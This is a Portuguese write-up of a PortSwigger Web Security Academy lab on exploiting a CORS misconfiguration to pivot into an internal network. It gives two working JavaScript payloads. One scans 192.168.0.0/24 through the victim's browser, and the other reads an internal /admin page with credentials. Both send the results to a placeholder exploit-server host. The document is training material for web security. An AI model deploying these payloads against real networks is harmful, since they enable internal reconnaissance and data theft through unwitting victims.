# Lab 04 — CORS Vulnerability with Internal Network Pivot Attack

**Nível:** Expert
**URL:** https://portswigger.net/web-security/cors/lab-internal-network-pivot-attack
**Categoria:** CORS

## Objetivo

Descobrir endpoint interno via scan CORS e exfiltrar dados de rede interna em múltiplas fases.

## Vulnerabilidade

O servidor tem CORS misconfiguration que permite que o navegador da vítima (dentro da rede interna) faça requisições cross-origin para serviços internos. O ataque usa o navegador da vítima como proxy para escanear e acessar serviços que não são acessíveis diretamente pelo atacante externo.

## Passos para resolver

1. Montar exploit de scan de rede interna e hospedar no exploit server
2. Entregar à vítima → verificar log para descobrir IP ativo na rede interna
3. Montar exploit de acesso ao endpoint interno com o IP descoberto
4. Exfiltrar dados sensíveis do serviço interno

## Exploit / Payload

**Fase 1 — Scan de rede interna:**

```html
<script>
  // Escanear range de IPs interno para encontrar servidor web
  var targets = [];
  for (var i = 1; i <= 254; i++) {
    targets.push('192.168.0.' + i);
  }

  targets.forEach(function(ip) {
    var req = new XMLHttpRequest();
    req.timeout = 500;
    req.onload = function() {
      // IP respondeu — exfiltrar
      fetch('https://SEU-EXPLOIT-SERVER.exploit-server.net/log?ip=' + ip);
    };
    req.open('GET', 'http://' + ip + '/', true);
    req.send();
  });
</script>
```

**Fase 2 — Exploit do endpoint interno (após descobrir IP):**

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    // Exfiltrar resposta do serviço interno
    location = 'https://SEU-EXPLOIT-SERVER.exploit-server.net/log?data='
               + encodeURIComponent(this.responseText);
  };
  // Substituir pelo IP descoberto no scan
  req.open('GET', 'http://192.168.0.X/admin', true);
  req.withCredentials = true;
  req.send();
</script>
```

## Por que funciona

O ataque usa o navegador da vítima como um proxy interno involuntário. Quando a vítima acessa o exploit no exploit server, o JavaScript executa no navegador — que está dentro da rede corporativa. O código faz requisições para IPs internos (192.168.0.0/24) que são inacessíveis diretamente pelo atacante externo. Quando um IP responde, isso indica que há um servidor web interno naquele endereço. Na segunda fase, o mesmo mecanismo é usado para acessar endpoints sensíveis no servidor interno descoberto. Como o navegador da vítima faz as requisições de dentro da rede, os serviços internos as aceitam. Se o servidor interno tiver misconfiguration CORS ou não implementar CORS de forma restritiva, a resposta é legível pelo script, permitindo a exfiltração.
